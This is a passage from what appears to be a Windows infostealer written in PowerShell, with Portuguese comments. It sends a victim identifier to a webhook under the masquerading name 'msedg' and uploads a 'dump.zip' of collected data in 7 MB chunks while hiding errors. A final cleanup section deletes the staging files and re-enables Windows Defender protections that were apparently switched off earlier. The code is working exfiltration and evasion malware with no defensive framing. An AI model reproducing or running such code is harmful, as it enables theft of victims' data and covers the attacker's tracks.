  $wc.Headers.Add('User-Agent', 'Mozilla/5.0')
  $wc.Headers.Add('Content-Type', "multipart/form-data; boundary=$B")
  $wc.UploadData($WH, 'POST', $ms.ToArray()) | Out-Null
  $wc.Dispose(); $ms.Dispose()
}

try {
  $hj = @{ content = "**$id** | $(Get-Date -Format 'dd/MM/yyyy HH:mm')"; username = 'msedg' } | ConvertTo-Json -Compress
  $wc0 = New-Object Net.WebClient
  $wc0.Headers.Add('Content-Type', 'application/json')
  $wc0.UploadString($WH, 'POST', $hj) | Out-Null
  $wc0.Dispose()
} catch {}
Start-Sleep -Milliseconds 800

if (Test-Path $zip) {
  $all = [IO.File]::ReadAllBytes($zip)
  $limit = 7MB
  if ($all.Length -le $limit) {
    try { Send-Part $all 'dump.zip' (@{ content = "`u{1F4E6} dump.zip ($([math]::Round($all.Length/1MB,2)) MB)"; username = 'msedg' } | ConvertTo-Json -Compress) } catch {}
  } else {
    $parts = [math]::Ceiling($all.Length / $limit)
    for ($i = 0; $i -lt $parts; $i++) {
      $start = $i * $limit
      $len = [math]::Min($limit, $all.Length - $start)
      $chunk = New-Object byte[] $len
      [Array]::Copy($all, $start, $chunk, 0, $len)
      $nm = "dump.zip.{0:D3}" -f ($i + 1)
      try { Send-Part $chunk $nm (@{ content = "parte $($i+1)/$parts de dump.zip"; username = 'msedg' } | ConvertTo-Json -Compress) } catch {}
      Start-Sleep -Seconds 2
    }
  }
}

# =====================================================================
# 14. LIMPEZA + restaura defender
# =====================================================================
try { Remove-Item $stage -Recurse -Force -EA 0 } catch {}
try { Remove-Item $zip -Force -EA 0 } catch {}
if ($isAdmin) {
  try {
    Set-MpPreference -DisableRealtimeMonitoring $false -EA 0
    Set-MpPreference -DisableIOAVProtection $false -EA 0
    Set-MpPreference -DisableScriptScanning $false -EA 0
  } catch {}
}
exit
